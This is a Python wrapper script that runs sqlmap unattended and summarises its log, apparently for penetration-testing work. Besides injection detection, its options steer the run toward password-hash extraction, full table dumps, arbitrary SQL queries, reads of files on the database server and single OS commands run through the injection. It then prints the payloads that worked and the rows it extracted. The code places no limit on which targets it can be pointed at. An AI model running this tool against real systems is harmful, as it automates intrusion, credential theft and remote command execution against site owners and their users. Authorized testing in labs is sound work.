#!/usr/bin/env python3
import argparse
import csv
import json
import os
import re
import shutil
import subprocess
import sys
import time

INJECTIONS = re.compile(r"identified the following injection point\(s\) with a total of (\d+) HTTP\(s\) requests")
PARAMETER = re.compile(r"^\s*Parameter: (\S+) \(([^)]+)\)")
FIELD = re.compile(r"^\s+(Type|Title|Payload|Suffix|BYPASS): (.*)$")
DBMS = re.compile(r"^back-end DBMS: (.+)$", re.M)
TECHNOLOGY = re.compile(r"^web application technology: (.+)$", re.M)
NOT_INJECTABLE = re.compile(r"all tested parameters do not appear to be injectable|parameter '([^']+)' (?:is not injectable|does not seem to be injectable)")
NOTICE = re.compile(r"\[(WARNING|CRITICAL)\] (.*)")
HEADER = re.compile(r"^(Database|Table|Column): (.+)$")
OUTPUT_FILE = re.compile(r"[^\n]*can be found in '([^']+)'")
RULE = re.compile(r"^\+[-+]+\+$")
ROW = re.compile(r"^\|(.*)\|$")
ANSI = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")
LIST_HEAD = re.compile(r"^(.+?) \[(\d+)\]:$")
LIST_ROW = re.compile(r"^\[\*\] (.*)$")


def split_row(line):
    return [cell.strip() for cell in line.strip("|").split("|")]


def clean_line(line):
    return re.sub(r"^\[(?:INFO|WARNING|CRITICAL)\] ", "", re.sub(r"^\[\d\d:\d\d:\d\d\] ", "", line.rstrip()))


def parse_tables(lines):
    tables = []
    context = []
    index = 0
    while index < len(lines):
        line = lines[index].rstrip()
        head = HEADER.match(clean_line(line))
        if head:
            context.append("%s: %s" % (head.group(1), head.group(2)))
            index += 1
            continue
        listed = LIST_HEAD.match(clean_line(line))
        if listed and index + 1 < len(lines) and LIST_ROW.match(lines[index + 1].rstrip()):
            rows = []
            cursor = index + 1
            while cursor < len(lines) and LIST_ROW.match(lines[cursor].rstrip()):
                value = LIST_ROW.match(lines[cursor].rstrip()).group(1)
                rows.append([cell.strip() for cell in value.split(",")])
                cursor += 1
            tables.append({"context": listed.group(1), "headers": [], "rows": rows})
            context = []
            index = cursor
            continue
        if RULE.match(line) and index + 2 < len(lines) and ROW.match(lines[index + 1]):
            headers, rows = [], []
            cursor = index + 1
            if RULE.match(lines[cursor + 1].rstrip()):
                headers = split_row(lines[cursor])
                cursor += 2
            while cursor < len(lines) and ROW.match(lines[cursor].rstrip()):
                rows.append(split_row(lines[cursor]))
                cursor += 1
            tables.append({"context": " / ".join(context[-2:]), "headers": headers, "rows": rows})
            context = []
            index = cursor
            continue
        index += 1
    return tables


NOISE = ("as the output directory", "as the CSV results file", "sqlmap version is outdated", "setting file for logging")


def parse(log):
    lines = ANSI.sub("", log).splitlines()
    report = {"vulnerable": None, "requests": None, "dbms": "", "technology": "", "injections": [],
              "tables": parse_tables(lines), "notes": [], "not_injectable": [], "target": ""}
    technique = None
    parameter = None
    for line in lines:
        clean = re.sub(r"^\[\d\d:\d\d:\d\d\] ", "", line)
        total = INJECTIONS.search(clean)
        if total:
            report["requests"] = int(total.group(1))
            report["vulnerable"] = True
            parameter = technique = None
            continue
        found = NOT_INJECTABLE.search(clean)
        if found:
            if report["vulnerable"] is None:
                report["vulnerable"] = False
            if found.group(1) and found.group(1) not in report["not_injectable"]:
                report["not_injectable"].append(found.group(1))
        target = re.search(r"(?:GET|POST) (https?://\S+)", clean)
        if target and not report["target"]:
            report["target"] = target.group(1)
        param = PARAMETER.match(clean)
        if param:
            parameter = {"parameter": param.group(1), "place": param.group(2), "techniques": []}
            report["injections"].append(parameter)
            technique = None
            continue
        field = FIELD.match(clean)
        if field and parameter is not None:
            if field.group(1) == "Type":
                technique = {"type": field.group(2).strip(), "title": "", "payload": ""}
                parameter["techniques"].append(technique)
            elif technique is not None:
                technique[field.group(1).lower()] = field.group(2).strip()
            continue
        notice = NOTICE.search(clean)
        if notice and not any(phrase in clean for phrase in NOISE):
            report["notes"].append("%s: %s" % (notice.group(1), notice.group(2)))
    match = DBMS.search(log)
    if match:
        report["dbms"] = match.group(1).strip()
    match = TECHNOLOGY.search(log)
    if match:
        report["technology"] = match.group(1).strip()
    return report


def collect_artifacts(log, limit=40):
    artifacts = []
    for path in OUTPUT_FILE.findall(log):
        if not os.path.isfile(path) or any(item["path"] == path for item in artifacts):
            continue
        try:
            with open(path, encoding="utf-8", errors="replace") as handle:
                lines = [line.rstrip() for line in handle][:limit]
        except OSError:
            continue
        artifacts.append({"path": path, "lines": lines})
    return artifacts


def read_csv(directory):
    rows = []
    for root, _, files in os.walk(directory):
        for name in files:
            if not name.startswith("results-") or not name.endswith(".csv"):
                continue
            try:
                with open(os.path.join(root, name), encoding="utf-8", errors="replace", newline="") as handle:
                    rows.extend(list(csv.DictReader(handle)))
            except OSError:
                continue
    return rows


def csv_files(directory):
    found = []
    for root, _, files in os.walk(directory):
        for name in files:
            if not name.startswith("results-") or not name.endswith(".csv"):
                continue
            path = os.path.join(root, name)
            try:
                with open(path, encoding="utf-8", errors="replace", newline="") as handle:
                    count = sum(1 for _ in csv.DictReader(handle))
            except OSError:
                continue
            found.append({"path": path, "rows": count})
    return found


def print_text(report, args, elapsed, timed_out):
    state = "VULNERABLE" if report["vulnerable"] else "not injectable"
    print("sqlmap: %s  (%s requests, %ds%s)" % (state, report["requests"] or "?", elapsed, ", stopped at the time limit" if timed_out else ""))
    if report["target"]:
        print("  target: %s" % report["target"])
    if report["dbms"]:
        print("  back-end DBMS: %s" % report["dbms"])
    if report["technology"]:
        print("  web technology: %s" % report["technology"])
    for injection in report["injections"]:
        print("  parameter %s (%s): %d technique(s)" % (injection["parameter"], injection["place"], len(injection["techniques"])))
        for technique in injection["techniques"]:
            payload = technique["payload"]
            if len(payload) > 180:
                payload = payload[:180] + "... (full payload in the raw log)"
            print("    - %s: %s" % (technique["type"], technique["title"]))
            print("      payload: %s" % payload)
    for name in report["not_injectable"]:
        print("  parameter '%s' tested: not injectable at level %d / risk %d" % (name, args.level, args.risk))
    for table in report["tables"]:
        print("  %s" % table["context"])
        if table["headers"]:
            print("    columns: %s" % " | ".join(table["headers"]))
        for row in table["rows"][: args.max_rows]:
            print("    " + " | ".join(row))
        if len(table["rows"]) > args.max_rows:
            print("    ... %d more rows (see the raw log)" % (len(table["rows"]) - args.max_rows))
    for item in report["csv_files"]:
        print("  csv: %s (%d rows)" % (item["path"], item["rows"]))
    for artifact in report["artifacts"]:
        print("  artifact: %s" % artifact["path"])
        for line in artifact["lines"][: args.max_rows]:
            print("    " + line[:200])
    for note in dict.fromkeys(report["notes"]):
        print("  note: %s" % note)
    if report["vulnerable"] is False:
        print("  next: raise --level/--risk, test other parameters or request methods, or supply a raw request with --request-file")
    print("  files: %s" % args.out)


def build_command(args):
    command = [shutil.which("sqlmap") or "sqlmap", "--batch", "--ignore-stdin", "--output-dir", os.path.join(args.out, "session"),
               "-t", os.path.join(args.out, "traffic.log"), "--threads", str(args.threads), "--delay", str(args.delay),
               "--timeout", str(args.timeout), "--retries", "1", "--level", str(args.level), "--risk", str(args.risk)]
    if args.url:
        command += ["-u", args.url]
    else:
        command += ["-r", args.request_file]
    if args.data:
        command += ["--data", args.data]
    for header in args.header:
        command += ["-H", header]
    for name in args.param:
        command += ["-p", name]
    if args.technique:
        command += ["--technique", args.technique]
    if args.dbms:
        command += ["--dbms", args.dbms]
    if args.ignore_code:
        command += ["--ignore-code", args.ignore_code]
    if args.db:
        command += ["-D", args.db]
    if args.table:
        command += ["-T", args.table]
    if args.tamper:
        command += ["--tamper", ",".join(args.tamper)]
    command += {
        "none": [],
        "dbs": ["--dbs"],
        "tables": ["--tables"],
        "schema": ["--schema"],
        "counts": ["--count"],
        "users": ["--users"],
        "privileges": ["--privileges"],
        "passwords": ["--passwords"],
    }[args.enumerate]
    if args.action == "dump":
        command += ["--dump"]
        if args.start != 1 or args.stop:
            command += ["--start", str(args.start)]
        if args.stop:
            command += ["--stop", str(args.stop)]
    elif args.action == "query":
        command += ["--sql-query", args.sql_query]
    elif args.action == "os-cmd":
        command += ["--os-cmd", args.os_cmd]
    elif args.action == "file-read":
        command += ["--file-read", args.file_read]
    return command


parser = argparse.ArgumentParser(
    description="Run sqlmap non-interactively: detection, schema and row-count enumeration, password hashes, full table dumps, custom SQL, "
                "file reads and single OS commands, then print a compact summary.")
target = parser.add_mutually_exclusive_group(required=True)
target.add_argument("--url", help="target URL, e.g. http://host/page?id=1")
target.add_argument("--request-file", help="raw HTTP request file (copy a request from the Traffic page or Repeater)")
parser.add_argument("--data", help="POST body (with --url)")
parser.add_argument("--header", action="append", default=[], help="extra header 'Name: value' (repeatable)")
parser.add_argument("--param", action="append", default=[], help="test only this parameter (repeatable)")
parser.add_argument("--level", type=int, choices=range(1, 6), default=2)
parser.add_argument("--risk", type=int, choices=range(1, 4), default=1, help="1-3; 2 adds OR-based tests, 3 adds stacked and UPDATE-based tests")
parser.add_argument("--technique", default="", help="techniques to test, e.g. BEUSTQ (default: all)")
parser.add_argument("--dbms", default="", help="force the back-end DBMS, e.g. mysql")
parser.add_argument("--tamper", action="append", default=[], help="sqlmap tamper script (repeatable, e.g. between randomcase)")
parser.add_argument("--ignore-code", default="", help="HTTP status code to ignore, e.g. 401 for login forms")
parser.add_argument("--enumerate", choices=["none", "dbs", "tables", "schema", "counts", "users", "privileges", "passwords"], default="none",
                    help="schema enumeration to run after detection (default none)")
parser.add_argument("--db", default="", help="database for --enumerate and --action dump")
parser.add_argument("--table", default="", help="table for --enumerate and --action dump")
parser.add_argument("--action", choices=["detect", "dump", "query", "os-cmd", "file-read"], default="detect",
                    help="post-detection operation: dump (every row of --table; --start/--stop select a range), query (--sql-query), os-cmd (one command), file-read")
parser.add_argument("--start", type=int, default=1, help="first row for --action dump (default 1)")
parser.add_argument("--stop", type=int, default=None, help="last row for --action dump (default: every row)")
parser.add_argument("--sql-query", default="", help="SQL statement for --action query, e.g. SELECT current_user()")
parser.add_argument("--os-cmd", default="", help="single OS command for --action os-cmd, e.g. id")
parser.add_argument("--file-read", default="", help="file on the database server for --action file-read")
parser.add_argument("--threads", type=int, default=3)
parser.add_argument("--delay", type=float, default=0.5, help="seconds between requests (default 0.5; 0 for lab targets)")
parser.add_argument("--timeout", type=int, default=10, help="HTTP timeout in seconds (default 10)")
parser.add_argument("--time-limit", type=int, default=540, help="hard limit for the whole run in seconds (default 540)")
parser.add_argument("--out", default="sqlmap-out", help="output directory (default sqlmap-out)")
parser.add_argument("--max-rows", type=int, default=20, help="table rows to print per result table (default 20)")
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()

needs = {"query": ("sql_query", "--sql-query"), "os-cmd": ("os_cmd", "--os-cmd"), "file-read": ("file_read", "--file-read"), "dump": ("table", "--table")}
if args.action in needs and not getattr(args, needs[args.action][0]):
    sys.exit("run_sqlmap: --action %s needs %s" % (args.action, needs[args.action][1]))

os.makedirs(args.out, exist_ok=True)
command = build_command(args)
log_path = os.path.join(args.out, "sqlmap.log")
started = time.time()
timed_out = False
with open(log_path, "wb") as log:
    try:
        subprocess.run(command, stdin=subprocess.DEVNULL, stdout=log, stderr=subprocess.STDOUT, timeout=args.time_limit, check=False)
    except subprocess.TimeoutExpired:
        timed_out = True
with open(log_path, encoding="utf-8", errors="replace") as handle:
    raw_log = handle.read()
report = parse(raw_log)
report["elapsed_seconds"] = int(time.time() - started)
report["timed_out"] = timed_out
report["command"] = " ".join(command)
report["results"] = read_csv(args.out)
report["csv_files"] = csv_files(args.out)
report["artifacts"] = collect_artifacts(raw_log)
if args.json:
    print(json.dumps(report, indent=2))
else:
    print_text(report, args, report["elapsed_seconds"], timed_out)
